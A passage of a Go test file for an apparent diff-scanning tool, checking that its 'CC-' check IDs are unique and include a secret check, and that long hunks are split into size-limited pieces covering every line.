	for _, c := range Checks() {
		if id := c.ID(); seen[id] || !strings.HasPrefix(id, "CC-") {
			t.Errorf("check id %q", id)
		}
		seen[c.ID()] = true
	}
	if !seen[CheckSecret] {
		t.Error("CC-SECRET is not among the checks")
	}
}

// TestPiecesCoverEveryUnit: the pieces of a hunk give every unit to the
// rules, none over the size the engine reads whole, each with a unit no
// piece had before, and a window always alone.
func TestPiecesCoverEveryUnit(t *testing.T) {
	var lines []string
	for i := range 3000 {
		lines = append(lines, strings.Repeat("l", i%700)+"\n")
	}
	lines = append(lines, strings.Repeat("w", 3*pieceBytes)+"\n", "after\n")
	us := units(Hunk{NewLine: 1, Added: lines})
	ps := pieces(us)
	seen, last := make([]bool, len(us)), -1
	for _, p := range ps {
		if p.to <= last || p.from >= p.to || len(joinUnits(us[p.from:p.to])) > 1<<20 {
			t.Fatalf("piece %+v after %d", p, last)
		}
		if us[p.from].window && p.to != p.from+1 {
			t.Errorf("a window with others: %+v", p)
		}
		for i := p.from; i < p.to; i++ {
			seen[i] = true
		}
		last = p.to - 1
	}
	if i := slices.Index(seen, false); i >= 0 {
		t.Errorf("unit %d is in no piece", i)
	}
	if n := len(us) - len(lines); n < 3 {
		t.Errorf("the long line is %d windows", n+1)
	}
}
